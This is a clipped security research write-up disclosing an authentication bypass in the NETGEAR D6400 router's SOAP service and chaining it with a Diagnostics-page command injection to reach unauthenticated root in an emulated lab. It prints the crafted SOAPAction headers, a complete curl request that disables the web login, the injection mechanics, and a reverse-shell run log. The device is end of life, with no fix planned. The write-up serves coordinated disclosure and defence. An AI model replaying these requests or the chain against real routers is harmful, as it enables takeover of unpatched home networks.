---
title: "Close Enough: Unauthenticated Root on the NETGEAR D6400"
source: https://chocapikk.com/posts/2026/netgear-d6400-soapaction-prefix-unauth-root/
source_host: chocapikk.com
clip_date: 2026-12-18T15:10:53+08:00
trace_id: 4ce9d40b-cfdc-4840-bb96-000fde8c2c08
content_hash: 0ec97c6cac6b1b5521a9dfe1c6cc73b03bf1b0e13022c6353d3d20b5f390a1b3
status: synced
tags: []
series: null
feed_source: Chocapikk·漏洞/Android RE
ai_summary: null
ai_summary_style: null
images_status:
  total: 1
  succeeded: 0
  failed_urls:
    - /img/netgear-d6400-soapaction-prefix-unauth-root/cover.png
notion_page_id: 43a75244-d011-8179-b70f-e161ecf61ab5
ioc:
  cves:
    - CVE-2020-10923
    - CVE-2025-7407
    - CVE-2026-144208
  cwes:
    - CWE-187
  hashes:
    - 1f339ea24e127a2a5e52708e3e3b6ef38f866dd10cff4a1f78db5c64b81c48f8
    - b72eb9531bf5a2470efbd3824a0fba765f49e313fa350a20dcf9dd187905bcc9
    - ef0af6d2ba426583509fffa5114c9aff24f893e37ade25403460e8c7f21022a9
  domains: []
  tools: []
  techniques: []
---

![⚠️ 图片托管失败 · Close Enough: Unauthenticated Root on the NETGEAR D6400](https://chocapikk.com/img/netgear-d6400-soapaction-prefix-unauth-root/cover.png) Table of Contents

> **Original disclosure:** This research was coordinated and first published by VulnCheck: [netgear-d6400-soapaction-prefix-unauth-root](https://www.vulncheck.com/blog/netgear-d6400-soapaction-prefix-unauth-root). This post is my technical write-up.

Today, VulnCheck is disclosing one vulnerability, [CVE-2026-144208](https://nvd.nist.gov/vuln/detail/CVE-2026-144208), an authentication bypass in the SOAP management service of the NETGEAR D6400, an AC1600 VDSL/ADSL modem router. It is being disclosed under VulnCheck’s [coordinated vulnerability disclosure policy](https://vulncheck.com/vulnerability-disclosure-policy). The D6400 is in NETGEAR’s CNA scope, so NETGEAR assigned the ID and published it in its [December 2026 Security Advisory](https://kb.netgear.com/000071028/December-2026-NETGEAR-Security-Advisory) ([VulnCheck advisory](https://www.vulncheck.com/advisories/netgear-d6400-1.0.0.114-authentication-bypass-via-upnpd-soapaction)). The product is end of life, and no firmware fixes are planned. The bypass was found while reproducing the [CVE-2025-7407](https://nvd.nist.gov/vuln/detail/CVE-2025-7407) `diag.cgi` command injection from NETGEAR’s own firmware images, and the two were chained to a root shell with no credentials against a lab that boots the D6400 1.0.0.114 firmware under QEMU.

The whole bug fits in three sentences:

-   The router lets one SOAP action run before login, `Authenticate`, **which is reasonable**, since a client has to log in somehow.
-   It recognizes that action by comparing the first 58 bytes of the `SOAPAction` value and nothing after them, **which is less reasonable**.
-   It then picks the method to run by searching the rest of the request for a method name, **which is how `AuthenticateDeviceConfig:1#SetEnable` becomes a valid sentence**.

So a request that starts like a login is treated as a login, and is then executed as whatever else it mentions. One of the things it can mention is `SetEnable`, which tells the router it has just come out of the box. A router that has just come out of the box has no password yet, so its web interface stops asking for one. From there, [CVE-2025-7407](https://nvd.nist.gov/vuln/detail/CVE-2025-7407) is a command injection as root in a page that no longer needs credentials.

The service listens on the router’s LAN address, so the attacker has to be on the LAN or Wi-Fi. No login, cookie or session is needed past that.

## Why this box

[CVE-2025-7407](https://nvd.nist.gov/vuln/detail/CVE-2025-7407) is an OS command injection in the Diagnostics page of the D6400, and like most router command injections it is filed as authenticated: the page asks for the administrator’s credentials. That one word carries the whole risk rating. An authenticated root command injection on a home router is a bad day for someone who already lost their password. The same injection without the password is an initial access vector for anyone on the network.

So the question we ask on every one of these is the same: is the login really in the way? A CVE description cannot answer that. It describes one page of one daemon, and a router is several daemons written years apart that trust each other more than they should. So we do not start from the description. We boot the vendor’s firmware, find the vulnerable page, and read everything that stands between it and the network. An n-day rebuilt this way is rarely alone, because the image ships all the code the advisory never mentioned. Last time it was [a Xiaomi router that hands out its password hash](https://vulncheck.com/blog/xiaomi-mi-router-3-pass-the-hash-unauth-root). This time the login belongs to `httpd`, and `upnpd`, a second daemon on another port, was happy to switch it off.

## Reading the firmware

NETGEAR published the firmware on its download server. The reference build is D6400 1.0.0.114, the last release:

-   Firmware archive `D6400-V1.0.0.114_1.0.114.zip`, SHA-256 `1f339ea24e127a2a5e52708e3e3b6ef38f866dd10cff4a1f78db5c64b81c48f8`.
-   `.chk` image inside the archive, SHA-256 `b72eb9531bf5a2470efbd3824a0fba765f49e313fa350a20dcf9dd187905bcc9`.
-   `/usr/sbin/upnpd`, SHA-256 `ef0af6d2ba426583509fffa5114c9aff24f893e37ade25403460e8c7f21022a9`.

Six builds were examined for the bypass: 1.0.0.44, 1.0.0.78, 1.0.0.88, 1.0.0.104, 1.0.0.108 and 1.0.0.114. The `upnpd` binaries were read with radare2 and the r2ghidra decompiler, and four of the builds (1.0.0.44, 1.0.0.78, 1.0.0.88 and 1.0.0.114) were booted unmodified under full-system QEMU (big-endian MIPS) and attacked there. No physical D6400 was used. Every request and every line of logic below comes from that recovered code and from the running lab.

Two daemons matter here. `httpd` is the web management server on port 80, the one with the login and the Diagnostics page. `upnpd` is a separate daemon that serves the router’s SOAP management interface on TCP port 5000, an XML API that reads and changes the router’s configuration. `upnpd` does not listen on every interface. Its socket setup, `upnp_sockeInit`, binds port 5000 to the address of `br0`, the LAN bridge, which it reads with `ioctl(SIOCGIFADDR)`, and in the 1.0.0.114 lab the listener was `192.168.0.1:5000`.

## The first 58 bytes (CVE-2026-144208, CWE-187)

`upnpd` handles any POST whose URL contains `soap/server_sa`. Every such request goes through one function, `sa_method_check` (at `0x00439df8` in 1.0.0.114), which decides whether the caller is logged in and then runs the requested method. It is the single gate in front of all eight SOAP services.

The function finds the text `SOAPAction:` in the request and looks at what follows. A caller can pass without a login when that text begins with one of two actions that must work before login, `ParentalControl:1#Authenticate` and `DeviceConfig:1#SOAPLogin`. Any other caller must come from the router’s own LAN address, have its MAC address listed in `/tmp/opendns_auth.tbl`, or present a valid `sess_id` cookie.

Shortened, with names simplified, the decompiled logic is:

```c
action = stristr(request, "SOAPAction:") + strlen("SOAPAction:");
for (i = 0; i != 8; i++) { /* eight service names, ParentalControl is the last */
    strncpy(line, action, min(0x7f, strchr(action, '\r') - action));
    if (stristr(line, service_name[i]) != 0) { service = i; break; }
}
cookie = stristr(request, "Cookie:");
if (cookie == 0 || /* SOAPLogin action, or no sess_id= */) {
    if (strcmp(inet_ntoa(client), acosNvramConfig_get("lan_ipaddr")) != 0 &&
        strncmp(action, " urn:NETGEAR-ROUTER:service:ParentalControl:1#Authenticate", 0x3a) != 0 &&
        strncmp(action, " \"urn:NETGEAR-ROUTER:service:ParentalControl:1#Authenticate\"", 0x3c) != 0 &&
        strncmp(action, " urn:NETGEAR-ROUTER:service:DeviceConfig:1#SOAPLogin", 0x34) != 0 &&
        strncmp(action, " \"urn:NETGEAR-ROUTER:service:DeviceConfig:1#SOAPLogin\"", 0x36) != 0) {
        /* otherwise the client's MAC must be in /tmp/opendns_auth.tbl, or: refuse */
    }
} else if (check_session(sess_id_value) == 0) goto refuse;
result = dispatch(service, ..., socket); /* picks the method with sa_findKeyword() */

/* sa_findKeyword */
strcpy(name, sa_stringOut(keyword_index));
return stristr(request, name) != 0;
```

Three different pieces of code read the same header, and they do not agree on what it says:

-   The login exemption is a `strncmp()` over the first `0x3a` (58) bytes, which is exactly the length of the unquoted `Authenticate` string. Nothing after the word `Authenticate` is compared, and nothing checks that the value ends there.
-   The service is the first of eight service names found anywhere in the first 127 bytes of that line, in table order. `ParentalControl` is the last entry of the table, so any other service named in the line wins over it.
-   The method is chosen by `sa_findKeyword` (at `0x0042448c`), a case-insensitive substring search for each method name over the request.

A `SOAPAction` value that starts with the `ParentalControl:1#Authenticate` action and continues with `DeviceConfig:1#GetInfo` therefore passes the login test as `Authenticate` and is dispatched as `GetInfo` of the `DeviceConfig` service. Against the 1.0.0.114 lab, the ordinary header is refused:

```http
POST /soap/server_sa HTTP/1.1
Host: 192.168.0.1:5000
Content-Type: text/xml
SOAPAction: urn:NETGEAR-ROUTER:service:DeviceConfig:1#GetInfo
```

That request (SOAP body left out here), with no login and no cookie, answers `ResponseCode` 401. This one answers `ResponseCode` 000 with the settings:

```http
POST /soap/server_sa HTTP/1.1
Host: 192.168.0.1:5000
Content-Type: text/xml
SOAPAction: urn:NETGEAR-ROUTER:service:ParentalControl:1#AuthenticateDeviceConfig:1#GetInfo
```

The searches cover the whole request, not only the header value. A `SOAPAction` that is exactly the exempt value, with `DeviceConfig` and `GetInfo` named only in the body, also ran `GetInfo`.

Because the flaw is in the common gate and not in one handler, it is not limited to reads. Through the crafted value, 1.0.0.114 ran `GetInfo`, `SetEnable` and `GetConfigInfo` of `DeviceConfig` and `GetInfo` of `LANConfigSecurity` with `ResponseCode` 000, and refused each of them with 401 when the header was ordinary. Methods that change configuration answered the same way: `ConfigurationStarted`, `ConfigurationFinished` and `UpdateAdminPassword` of `DeviceConfig`, and `SetConfigPassword` of `LANConfigSecurity`, each 401 with the ordinary header and 000 through the crafted one. `UpdateAdminPassword` still checks its `OldPassword` parameter (`ResponseCode` 001 with a wrong value). We claim only the 000 answer for both password methods: after them, the lab web interface still accepted the previous administrator password and rejected the new ones, so we did not show a password change through this path. The effect we did show is the one of `SetEnable`, below.

The two oldest builds examined, 1.0.0.44 and 1.0.0.78, do not even compare a prefix. Their check is a `strstr()` for the word `Authenticate` anywhere after `SOAPAction:`, which was confirmed on the 1.0.0.44 lab. The 58-byte comparison is the stricter, later version.

The comparison itself is not new. It is the `sa_method_check` weakness published for the NETGEAR R6700 as [CVE-2020-10923](https://nvd.nist.gov/vuln/detail/CVE-2020-10923), whose record names only the R6700. The D6400 was not covered by that record or any other one we found, and its two last builds, 1.0.0.108 and 1.0.0.114 (October 2021 and February 2022 based on the file dates in the archives), still carry the flaw. [CVE-2026-144208](https://nvd.nist.gov/vuln/detail/CVE-2026-144208) is the record for the D6400.

## Back in the box: SetEnable and blank_state

An authentication bypass on the SOAP service already gives a lot of configuration access. The method that matters for the chain is `SetEnable` of `DeviceConfig`. Its `NewEnable` parameter is handled in the SOAP dispatcher of `upnpd` (`fcn.004305d4` in 1.0.0.114), which accepts only `0` or `1` and writes the value as it is into NVRAM, the router’s persistent key/value configuration store. Shortened, with the variable name simplified:

```c
/* upnpd 1.0.0.114, fcn.004305d4, parameter NewEnable */
if (strcmp(value, "1") != 0 && strcmp(value, "0") != 0)
    return 0x2be;
acosNvramConfig_set("blank_state", value);   /* call at 0x0043423c */
```

`blank_state` is the flag of the first-boot setup wizard, and `httpd` tests it for every request. The request parser of `httpd` (`fcn.0040a644` in 1.0.0.114, which names itself `parse_http_request` in its debug messages) opens with this test, and the whole login sits inside its first branch:

```c
/* httpd 1.0.0.114, parse_http_request (fcn.0040a644), shortened */
if (acosNvramConfig_match("blank_state", "1") == 0) {
    /* this branch is where the function looks for "Authorization: Basic"
       and reads http_username and http_passwd to compare them */
}
/* blank_state is "1": none of the above runs, the request goes on to handle_get() or handle_post() */
```

While the value is 1, the router considers that nobody has configured it yet, and `httpd` serves every page and every CGI without a login, because a new owner has to be able to finish the wizard. One unauthenticated SOAP request therefore removes the login of the web interface on port 80. On the 1.0.0.114 lab, with no `Authorization` header and no cookie in any request:

```console
$ curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:18064/RST_status.htm
HTTP 401, 151 bytes
$ curl -sv -X POST -H 'SOAPAction: urn:NETGEAR-ROUTER:service:ParentalControl:1#AuthenticateDeviceConfig:1#SetEnable' -H 'Content-Type: text/xml' --data '<?xml version="1.0"?><SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"><SOAP-ENV:Body><M1:SetEnable xmlns:M1="urn:NETGEAR-ROUTER:service:DeviceConfig:1"><NewEnable>1</NewEnable></M1:SetEnable></SOAP-ENV:Body></SOAP-ENV:Envelope>' http://127.0.0.1:15064/soap/server_sa
    <ResponseCode>000</ResponseCode>
$ curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:18064/RST_status.htm
HTTP 200, 1763 bytes
```

Ports 18064 and 15064 are the lab’s forwards to the web interface (80) and the SOAP service (5000). The verbose output of the SOAP request is cut down to its result line. The same `SetEnable` sent without the crafted prefix answers `ResponseCode` 401. Sent again through the crafted value with `NewEnable` 0, it puts the login back, and the web interface answers 401 again.

## From no password to root: CVE-2025-7407

With the login out of the way, the Diagnostics page is open. Its DNS lookup is handled inside `httpd` itself, not by a script, in `fcn.00437d8c` of 1.0.0.114. The function reads the `host_name` form field into a 256-byte buffer, formats it twice into a shell command line and passes the string to `system()` without filtering. With the buffer names simplified:

```c
/* httpd 1.0.0.114, fcn.00437d8c */
char cmd[0x100];
char host[0x100];

websGetVar_chkbuf(request, "host_name", host, 0x100);
sprintf(cmd, "echo lookupname %s > %s;nslookup %s >> %s", host, "/tmp/diag.conf", host, "/tmp/diag.conf");
system(cmd);
sendPage2Client("DIAG_diag.htm", socket);
```

Shell syntax in `host_name` runs as root. The CVE names firmware 1.0.0.114, and the same handler is present in all thirteen builds NETGEAR published for the D6400, from 1.0.0.44 on.

There is one constraint. `cmd` is 256 bytes on the stack and receives the field twice through an unbounded `sprintf()`, so a `host_name` of roughly 230 bytes or more overruns the saved registers and kills `httpd`, which nothing restarts. The exploit keeps every injected value to 97 bytes: it writes the payload to a file under `/tmp` one quoted `echo` line per request, and a last request joins the lines into `sh` and deletes the file.

## End to end

The chain is packaged as a [go-exploit](https://github.com/vulncheck-oss/go-exploit) module for VulnCheck’s Initial Access feed. By default it needs no credentials: it sends `SetEnable` with `NewEnable` 1 through the crafted `SOAPAction`, reads the Diagnostics page to learn the form action with its per-page token, posts the lookups that carry the injection, and sends `SetEnable` with `NewEnable` 0 so that the router asks for credentials again. The run below lands a root shell against the 1.0.0.114 lab (`172.19.0.1` is the attacker, the lab target is published on `127.0.0.1` with its web interface on port 80 and its SOAP service on port 5000):

```bash
chocapikk@pwntoaster:~/feed/cve-2025-7407$ ./build/cve-2025-7407_linux-amd64 -e -rhost 127.0.0.1 -rport 80 -c2 SimpleShellServer -lhost 172.19.0.1 -lport 1270
time=2026-11-28T22:11:02.438Z level=STATUS msg="Starting listener on 172.19.0.1:1270"
time=2026-11-28T22:11:02.438Z level=STATUS msg="Starting target" index=0 host=127.0.0.1 port=80 ssl=false "ssl auto"=false
time=2026-11-28T22:11:02.476Z level=SUCCESS msg="Unauthenticated path: the SOAP authentication bypass on port 5000 put the router in its setup state"
time=2026-11-28T22:11:02.497Z level=STATUS msg="Diagnostics page open, sending the host_name injection to diag.cgi"
time=2026-11-28T22:11:02.613Z level=SUCCESS msg="Caught new shell from 172.19.0.2:35966"
time=2026-11-28T22:11:02.613Z level=STATUS msg="Active shell from 172.19.0.2:35966"


BusyBox v1.17.2 (2022-01-03 10:15:05 CST) built-in shell (ash)
Enter 'help' for a list of built-in commands.

# time=2026-11-28T22:11:02.813Z level=STATUS msg="Setup state cleared, the router asks for credentials again"
time=2026-11-28T22:11:02.814Z level=STATUS msg="Waiting a maximum of 30 seconds for a session"
time=2026-11-28T22:11:02.814Z level=SUCCESS msg="Exploit successfully completed" exploited=true
whoami; grep Uid /proc/self/status; uname -a
admin
Uid:	0	0	0	0
Linux (none) 2.6.32.70 #1 Thu Feb 18 01:39:21 UTC 2016 mips GNU/Linux
# exit
time=2026-11-28T22:11:15.192Z level=STATUS msg="C2 received shutdown, killing server and client sockets for shell server"
time=2026-11-28T22:11:15.194Z level=STATUS msg="Connection closed for shell server: 172.19.0.2:35966"
time=2026-11-28T22:11:15.195Z level=STATUS msg="C2 server exited"
```

The firmware has no `id`, so the shell reads its UID from `/proc`; `admin` is the name this firmware gives UID 0. The first `SUCCESS` line is the bypass, and the shell arrives 137 milliseconds later. The router stays in its setup state for well under a second: the flag was set for 0.32 to 0.34 seconds in the five recorded 1.0.0.114 runs, the web interface answered 401 again afterwards, and the router’s settings dump was identical before and after a run. A run that is interrupted between the two SOAP requests leaves the web interface open to the LAN until `SetEnable` is sent again with `NewEnable` 0.

## What was and was not shown

-   Reachability is LAN side. `upnp_sockeInit` in `upnpd` 1.0.0.114 binds the SOAP port to the address of the `br0` LAN bridge, not to all interfaces, and the lab listener was on the LAN address only. The D6400 web interfaces that internet scanners index are `httpd` with remote management enabled (HTTPS on port 8443), which still asks for credentials; the bypass is not reachable through it. No WAN interface was up in the lab, so a device that forwards port 5000 to its own LAN address was not tested.
-   Everything was run on NETGEAR’s unmodified firmware under emulation, not on hardware. NETGEAR asked for a validation on a physical D6400; we do not own one, and sent the request transcript and a packet capture from the emulated 1.0.0.114 instead.
-   The bypass was run with the ordinary and the crafted request on 1.0.0.44 and 1.0.0.114, with the crafted request only on 1.0.0.78 and 1.0.0.88, and read statically on 1.0.0.104 and 1.0.0.108. All six carry it. No other D6400 release was examined for the bypass.
-   The comparison with the R6700 is a comparison with the published record of [CVE-2020-10923](https://nvd.nist.gov/vuln/detail/CVE-2020-10923), not a test on R6700 firmware.

## Timeline

-   2026-11-29: reported to VulnCheck disclosure.
-   2026-11-30: VulnCheck opened coordination with NETGEAR.
-   2026-12-02: NETGEAR acknowledged the report, noted that the D6400 is end of life, and asked for a validation on a physical device. The transcript and the packet capture from the emulated firmware were sent the same day.
-   2026-12-08: NETGEAR published [CVE-2026-144208](https://nvd.nist.gov/vuln/detail/CVE-2026-144208) in its [December 2026 Security Advisory](https://kb.netgear.com/000071028/December-2026-NETGEAR-Security-Advisory).
-   2026-12-17: VulnCheck publishes this disclosure.
-   2026-12-18: This technical write-up published on chocapikk.com.
-   Vendor fix: none. The D6400 has reached end of service, and NETGEAR plans no further firmware.

## Takeaway

The login check and the dispatcher read the same header, and each stopped reading where it was convenient. The check stopped after 58 bytes; the dispatcher kept going, and the gap between the two is a full authentication bypass of the SOAP service. On its own, that gives configuration access to anyone on the LAN. With `SetEnable` it also removes the login of the web interface, and every authenticated bug of that interface, starting with [CVE-2025-7407](https://nvd.nist.gov/vuln/detail/CVE-2025-7407), loses the word “authenticated”. The D6400 will not get a fix, so the only mitigation is who is allowed on the network behind it.

**Further reading:** For the previous router where reproducing an old command injection produced a new authentication bypass, read [Pass the Hash: Unauthenticated Root on the Xiaomi Mi Router 3 Family](https://vulncheck.com/blog/xiaomi-mi-router-3-pass-the-hash-unauth-root).

## About VulnCheck

VulnCheck empowers organizations to transcend the challenges of vulnerability prioritization. Our suite of solutions provides product managers, PSIRT teams, and threat hunters with the tools required for accelerated, high-precision operations and infinite efficiency.

Recognizing the industry-wide necessity for superior data velocity and accuracy, we deliver high-fidelity insights to the market. We remain committed to surfacing critical intelligence on vulnerability exploitation and emerging trends, leveraging our unique dataset to support the practitioner community.

To deepen your understanding of these threats, [VulnCheck Exploit & Vulnerability Intelligence](https://vulncheck.com/product/exploit-intelligence) provides comprehensive coverage of global threat actors. Register for a demo to explore our intelligence today.
